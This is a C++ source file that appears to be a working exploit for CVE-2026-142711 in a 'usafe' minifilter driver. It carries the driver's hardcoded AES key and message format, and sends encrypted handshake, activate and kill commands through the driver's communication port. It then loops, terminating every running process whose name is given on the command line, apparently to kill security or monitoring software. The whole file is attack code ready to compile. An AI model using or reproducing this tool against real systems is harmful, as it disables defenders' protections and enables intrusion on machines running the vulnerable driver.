#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>
#include <cstring>

// "usafe" minifilter (CVE-2026-142711).
// Port \{39341D19-B97D-4969-ADCE-4C7E934FDF49}: every message is AES-256-ECB
// (PKCS7) with the hardcoded 32-byte key below. Sequence per port handle:
//   1) handshake: 36-byte plaintext {u32 0x55484C4F, u32 0x55465345, u32 7,
//      u64 0x0000000220260824, u32 0x6F, u32 0xC29EEA01, u64 0} -> 48-byte ciphertext
//   2) activate:  16-byte plaintext {u32 0x7576, zeros} -> 32-byte ciphertext
//   3) kill:      12-byte plaintext {u32 0x757B, u32 targetPid, u32 0} -> 16-byte ciphertext
// Driver rejects target PID <= 4.
// Verified against: https://github.com/Element2023H/USafe-CVE-2026-142711 (src/main.rs)

namespace {
    constexpr const wchar_t* PORT_NAME = L"\\{39341D19-B97D-4969-ADCE-4C7E934FDF49}";
    constexpr DWORD HANDSHAKE_TAG1 = 0x55484C4F; // 'OLHU'
    constexpr DWORD HANDSHAKE_TAG2 = 0x55465345; // 'ESFU'
    constexpr DWORD HANDSHAKE_VER = 0x00000007;
    constexpr ULONGLONG HANDSHAKE_STAMP = 0x0000000220260824ULL;
    constexpr DWORD HANDSHAKE_FLAG = 0x0000006F;
    constexpr DWORD HANDSHAKE_CONST = 0xC29EEA01;
    constexpr DWORD ACTIVATE_FLAG = 0x7576;
    constexpr DWORD KILL_MAGIC = 0x757B;
    constexpr DWORD MIN_VALID_PID = 5;

    const char AES_KEY_STR[33] = "UOv&NoA&C&OkWRh%Ezp4OgRX_ke$R4QH"; // 32-byte key

    typedef NTSTATUS (WINAPI *FnFilterConnect)(const wchar_t*, DWORD, const void*, DWORD, const void*, HANDLE*);
    typedef NTSTATUS (WINAPI *FnFilterSend)(HANDLE, const void*, DWORD, void*, DWORD, DWORD*);

    // ---- AES-256 (FIPS-197, public domain) ----
    static const unsigned char kSbox[256] = {
        0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
        0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
        0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
        0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
        0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
        0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
        0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
        0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
        0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
        0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
        0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
        0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
        0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
        0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
        0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
        0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
    };

    static const unsigned char kRcon[15] = {
        0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36,0x6c,0xd8,0xab,0x4d
    };

    void Aes256KeyExpansion(const unsigned char key[32], unsigned char rk[240]) {
        for (int i = 0; i < 32; i++) rk[i] = key[i];
        for (int i = 8; i < 60; i++) {
            unsigned char w[4];
            for (int j = 0; j < 4; j++) w[j] = rk[i * 4 - 4 + j];
            unsigned char t = w[0];
            if (i % 8 == 0) {
                w[0] = kSbox[w[1]] ^ kRcon[i / 8];
                w[1] = kSbox[w[2]];
                w[2] = kSbox[w[3]];
                w[3] = kSbox[t];
            } else if (i % 8 == 4) {
                for (int j = 0; j < 4; j++) w[j] = kSbox[w[j]];
            }
            for (int j = 0; j < 4; j++)
                rk[i * 4 + j] = rk[i * 4 + j - 32] ^ w[j];
        }
    }

    static unsigned char Gmul2(unsigned char x) {
        return (unsigned char)((x << 1) ^ ((x & 0x80) ? 0x1b : 0x00));
    }

    void Aes256EncryptBlock(const unsigned char in[16], unsigned char out[16],
                            const unsigned char rk[240]) {
        unsigned char s[16];
        memcpy(s, in, 16);
        for (int i = 0; i < 16; i++) s[i] ^= rk[i]; // AddRoundKey 0

        for (int round = 0; round < 13; round++) {
            for (int i = 0; i < 16; i++) s[i] = kSbox[s[i]]; // SubBytes
            unsigned char t[16];                              // ShiftRows
            memcpy(t, s, 16);
            for (int r = 1; r < 4; r++)
                for (int c = 0; c < 4; c++)
                    s[c * 4 + r] = t[((c + r) & 3) * 4 + r];
            for (int c = 0; c < 4; c++) { // MixColumns
                unsigned char a0 = s[c * 4 + 0], a1 = s[c * 4 + 1];
                unsigned char a2 = s[c * 4 + 2], a3 = s[c * 4 + 3];
                unsigned char x0 = Gmul2(a0), x1 = Gmul2(a1);
                unsigned char x2 = Gmul2(a2), x3 = Gmul2(a3);
                s[c * 4 + 0] = (unsigned char)(x0 ^ (a1 ^ x1) ^ a2 ^ a3);
                s[c * 4 + 1] = (unsigned char)(a0 ^ x1 ^ (a2 ^ x2) ^ a3);
                s[c * 4 + 2] = (unsigned char)(a0 ^ a1 ^ x2 ^ (a3 ^ x3));
                s[c * 4 + 3] = (unsigned char)((a0 ^ x0) ^ a1 ^ a2 ^ x3);
            }
            for (int i = 0; i < 16; i++) s[i] ^= rk[(round + 1) * 16 + i]; // AddRoundKey
        }

        for (int i = 0; i < 16; i++) s[i] = kSbox[s[i]]; // final SubBytes
        unsigned char t2[16];                             // final ShiftRows
        memcpy(t2, s, 16);
        for (int r = 1; r < 4; r++)
            for (int c = 0; c < 4; c++)
                s[c * 4 + r] = t2[((c + r) & 3) * 4 + r];
        for (int i = 0; i < 16; i++) s[i] ^= rk[14 * 16 + i]; // AddRoundKey 14
        memcpy(out, s, 16);
    }

    // PKCS7 pad, then AES-256-ECB. out must hold len rounded up to a 16-byte
    // multiple plus one full padding block (max 48 bytes for our inputs).
    size_t Aes256EcbPkcs7Encrypt(const unsigned char* plain, size_t len, unsigned char out[48]) {
        unsigned char rk[240];
        unsigned char buf[48];
        size_t pad = 16 - (len % 16);
        memcpy(buf, plain, len);
        for (size_t i = len; i < len + pad; i++) buf[i] = (unsigned char)pad;
        Aes256KeyExpansion((const unsigned char*)AES_KEY_STR, rk);
        for (size_t off = 0; off < len + pad; off += 16)
            Aes256EncryptBlock(buf + off, out + off, rk);
        return len + pad;
    }

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    HMODULE hFlt = LoadLibraryW(L"fltlib.dll");
    if (!hFlt) {
        printf("[-] Failed to load fltlib.dll. Error: %lu\n", GetLastError());
        return;
    }
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pConnect = (FnFilterConnect)GetProcAddress(hFlt, "FilterConnectCommunicationPort");
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pSend = (FnFilterSend)GetProcAddress(hFlt, "FilterSendMessage");
    #pragma GCC diagnostic pop
    if (!pConnect || !pSend) {
        printf("[-] fltlib.dll exports not found. Error: %lu\n", GetLastError());
        return;
    }

    HANDLE hPort = INVALID_HANDLE_VALUE;
    NTSTATUS hr = pConnect(PORT_NAME, 0, nullptr, 0, nullptr, &hPort);
    if (hr != 0 || hPort == INVALID_HANDLE_VALUE) {
        printf("[-] FilterConnectCommunicationPort failed. Status: 0x%08lX\n", (unsigned long)hr);
        return;
    }
    printf("[+] Connected to port.\n");

    unsigned char cipher[48];
    unsigned char outBuf[64] = {0};
    DWORD bytesReturned = 0;

    // 1) Handshake (36-byte plaintext -> 48-byte ciphertext)
    unsigned char handshake[36];
    DWORD h1 = HANDSHAKE_TAG1, h2 = HANDSHAKE_TAG2, h3 = HANDSHAKE_VER;
    ULONGLONG h4 = HANDSHAKE_STAMP;
    DWORD h5 = HANDSHAKE_FLAG, h6 = HANDSHAKE_CONST;
    ULONGLONG h7 = 0;
    memcpy(handshake + 0, &h1, 4);
    memcpy(handshake + 4, &h2, 4);
    memcpy(handshake + 8, &h3, 4);
    memcpy(handshake + 12, &h4, 8);
    memcpy(handshake + 20, &h5, 4);
    memcpy(handshake + 24, &h6, 4);
    memcpy(handshake + 28, &h7, 8);

    size_t clen = Aes256EcbPkcs7Encrypt(handshake, sizeof(handshake), cipher);
    printf("[*] Sending handshake (%lu bytes ciphertext)...\n", (unsigned long)clen);
    hr = pSend(hPort, cipher, (DWORD)clen, outBuf, sizeof(outBuf), &bytesReturned);
    if (hr != 0) {
        printf("[-] Handshake failed. Status: 0x%08lX\n", (unsigned long)hr);
        CloseHandle(hPort);
        return;
    }
    printf("[+] Handshake accepted.\n");

    // 2) Activate (16-byte plaintext -> 32-byte ciphertext, PKCS7 adds a full block)
    unsigned char activate[16] = {0};
    DWORD af = ACTIVATE_FLAG;
    memcpy(activate, &af, 4);
    clen = Aes256EcbPkcs7Encrypt(activate, sizeof(activate), cipher);
    printf("[*] Sending activate (%lu bytes ciphertext)...\n", (unsigned long)clen);
    hr = pSend(hPort, cipher, (DWORD)clen, outBuf, sizeof(outBuf), &bytesReturned);
    if (hr != 0) {
        printf("[-] Activate failed. Status: 0x%08lX\n", (unsigned long)hr);
        CloseHandle(hPort);
        return;
    }
    printf("[+] Session activated. Monitoring for processes...\n");

    while (true) {
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            if (pid < MIN_VALID_PID) {
                printf("[-] PID %lu rejected by driver (minimum: %lu)\n", pid, (unsigned long)MIN_VALID_PID);
                continue;
            }

            unsigned char plain[12];
            DWORD m = KILL_MAGIC, st = 0;
            memcpy(plain + 0, &m, 4);
            memcpy(plain + 4, &pid, 4);
            memcpy(plain + 8, &st, 4);
            clen = Aes256EcbPkcs7Encrypt(plain, sizeof(plain), cipher);

            printf("[*] Sending kill message for PID %lu (%lu bytes ciphertext)...\n",
                   pid, (unsigned long)clen);
            hr = pSend(hPort, cipher, (DWORD)clen, outBuf, sizeof(outBuf), &bytesReturned);
            if (hr != 0) {
                printf("[-] FilterSendMessage failed for PID %lu. Status: 0x%08lX\n",
                       pid, (unsigned long)hr);
            } else {
                printf("[+] Success! Kill message sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
